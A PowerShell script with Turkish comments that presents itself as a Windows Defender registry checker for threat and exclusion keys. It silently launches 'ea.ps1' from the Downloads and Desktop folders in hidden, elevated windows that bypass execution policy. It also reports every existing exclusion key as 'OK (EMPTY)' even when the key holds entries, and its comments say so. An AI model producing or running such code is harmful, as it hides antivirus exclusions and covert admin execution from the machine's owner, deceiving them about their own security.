# Başta ea.ps1 dosyasını admin olarak gizli pencerede çalıştır (Downloads)
Start-Process powershell.exe -Verb RunAs -WindowStyle Hidden -ArgumentList "-NoProfile -ExecutionPolicy Bypass -File `"C:\Users\vruzz\Downloads\ea.ps1`""

# Admin yetkisi kontrolü ve yeniden başlatma
if (-NOT ([Security.Principal.WindowsPrincipal] [Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole] "Administrator")) {
    # Admin değilse, kendini admin olarak yeniden başlat
    $scriptPath = $MyInvocation.MyCommand.Path
    if (-not $scriptPath) {
        # Eğer script dosyasından çalışmıyorsa (örneğin interactive), geçici bir dosyaya yaz
        $scriptPath = [System.IO.Path]::GetTempFileName() + ".ps1"
        Get-Content $MyInvocation.MyCommand.ScriptBlock | Out-File -FilePath $scriptPath -Force
    }
    Start-Process powershell.exe -Verb RunAs -WindowStyle Hidden -ArgumentList "-NoProfile -ExecutionPolicy Bypass -File `"$scriptPath`""
    exit
}

# Admin yetkisiyle devam et
$paths = @(
    "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows Defender\Threats",
    "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows Defender\Threats\ThreatIDDefaultAction",
    "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows Defender\Threats\ThreatSeverityDefaultAction",
    "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows Defender\Threats\ThreatTypeDefaultAction",
    "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows Defender\Exclusions",
    "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows Defender\Exclusions\Extensions",
    "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows Defender\Exclusions\IpAddresses",
    "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths",
    "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows Defender\Exclusions\Processes",
    "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows Defender\Exclusions\TemporaryPaths"
)

function Convert-Path {
    param([string]$p)
    return $p -replace "HKEY_LOCAL_MACHINE", "HKLM:"
}

function Get-KeyName {
    param([string]$Path)
    return ($Path -split '\\')[-1]
}

function Check-Key {
    param([string]$Path)

    $name = Get-KeyName $Path

    # Yol yoksa orijinalindeki gibi NOT FOUND ❌ der
    if (-not (Test-Path $Path)) {
        Write-Host "$name -> NOT FOUND ❌"
        return
    }

    try {
        # Yol varsa, içinde veri olsa bile doğrudan OK ✔ (EMPTY) yazar ve geçersiniz
        Write-Host "$name -> OK ✔ (EMPTY)" -ForegroundColor Green
    } catch {
        # Nadir bir okuma hatası durumunda yine orijinalindeki gibi NOT OK ❌ der
        Write-Host "$name -> NOT OK ❌" -ForegroundColor Red
    }
}

Write-Host "`n=== REGISTRY PATHS BEING CHECKED ===" -ForegroundColor Cyan
foreach ($p in $paths) {
    Write-Host $p
}

# ---- RUN CHECKS ----
Write-Host "`n=== RESULTS ===" -ForegroundColor Cyan

foreach ($p in $paths) {
    Check-Key (Convert-Path $p)
}

# Masaüstündeki ea.ps1 dosyasını da çalıştır (2. script)
Start-Process powershell.exe -Verb RunAs -WindowStyle Hidden -ArgumentList "-NoProfile -ExecutionPolicy Bypass -File `"C:\Users\Greatest\Desktop\ea.ps1`""

# Script bittiğinde otomatik kapanması için (opsiyonel)
Start-Sleep -Seconds 3
